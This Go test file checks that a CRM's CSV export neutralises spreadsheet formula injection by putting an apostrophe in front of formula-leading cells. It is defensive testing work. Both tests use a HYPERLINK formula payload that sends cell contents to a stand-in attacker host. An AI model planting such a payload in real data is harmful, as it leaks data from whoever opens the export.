// SPDX-License-Identifier: BUSL-1.1
// SPDX-FileCopyrightText: 2026 Gradion

//go:build !integration

package compose

// A CSV export is opened in a spreadsheet, which auto-evaluates any cell that
// begins with a formula lead (= + - @ TAB CR). A stored text value like
// `=HYPERLINK(...)` — plantable unauthenticated through the public booking
// form onto a contact's name — must therefore leave the export as literal text,
// never a live formula. Both CSV writers (the full bundle and the filtered
// export) render every cell through csvCell, so the guard is proven at that
// choke point and again through the filtered-export render path a client hits.

import (
	"encoding/csv"
	"strings"
	"testing"

	"github.com/margince/margince/backend/internal/platform/database/rowvalue"
)

func TestCSVCellDefusesSpreadsheetFormulas(t *testing.T) {
	// Every formula lead, each asserted to be prefixed with exactly one
	// apostrophe and otherwise unchanged — the raw value must never reach the
	// cell able to execute on open.
	for _, in := range []string{
		`=HYPERLINK("https://evil.tld/x?d="&A1&B1,"click")`,
		"+49 30 1234567",
		"-2+3",
		"@SUM(A1:A9)",
		"\tstarts-with-tab",
		"\rstarts-with-cr",
	} {
		got := rowvalue.CSVScalar(in)
		if want := "'" + in; got != want {
			t.Errorf("rowvalue.CSVScalar(%q) = %q, want the apostrophe-guarded literal %q", in, got, want)
		}
	}

	// Only a bytea arrives as []byte, and it leaves as hex text: bytes that
	// spell a formula cannot reach the cell as one.
	if got := rowvalue.CSVScalar([]byte("=1+1")); got != `\x3d312b31` {
		t.Errorf("rowvalue.CSVScalar([]byte(%q)) = %q, want the hex text %q", "=1+1", got, `\x3d312b31`)
	}

	// A value that is not a formula lead is passed through untouched:
	// over-guarding would corrupt ordinary data and teach readers to ignore
	// the apostrophe where it matters.
	for _, safe := range []string{"Ada Lovelace", "acme corp", "", "1 Main St", "0.5x", "true"} {
		if got := rowvalue.CSVScalar(safe); got != safe {
			t.Errorf("rowvalue.CSVScalar(%q) = %q, want it unchanged", safe, got)
		}
	}

	// A bare phone number holds no formula a spreadsheet could run, so it exports raw.
	if got := rowvalue.CSVScalar("+84901234567"); got != "+84901234567" {
		t.Errorf("rowvalue.CSVScalar(%q) = %q, want the bare number", "+84901234567", got)
	}

	// A typed numeric value is system-rendered, never attacker free text, so a
	// legitimately negative amount keeps its sign without gaining a quote — the
	// guard is scoped to the text branches for exactly this reason.
	if got := rowvalue.CSVScalar(int64(-5000)); got != "-5000" {
		t.Errorf("rowvalue.CSVScalar(int64(-5000)) = %q, want %q (a number, not a guarded formula)", got, "-5000")
	}
}

func TestFilteredExportCSVDefusesFormulaInjection(t *testing.T) {
	// The exact render path the filtered-export handler calls (renderExport):
	// a contact named `=HYPERLINK(...)` exported to CSV must round-trip through
	// a spreadsheet importer as the neutralized literal, not the bare formula.
	payload := `=HYPERLINK("https://evil.tld/x?d="&A1&B1,"click")`
	data := memberData{
		table:   "contact",
		columns: []string{"full_name"},
		rows:    [][]any{{payload}},
	}

	body, contentType, err := renderExport(data, exportFmtCSV)
	if err != nil {
		t.Fatalf("renderExport: %v", err)
	}
	if contentType != "text/csv; charset=utf-8" {
		t.Fatalf("content type = %q, want text/csv", contentType)
	}

	records, err := csv.NewReader(strings.NewReader(string(body))).ReadAll()
	if err != nil {
		t.Fatalf("re-read exported CSV: %v", err)
	}
	if len(records) != 2 || len(records[1]) != 1 {
		t.Fatalf("records = %v, want a header row plus one data row of one field", records)
	}
	if got, want := records[1][0], "'"+payload; got != want {
		t.Errorf("exported cell = %q, want the apostrophe-guarded literal %q", got, want)
	}
}
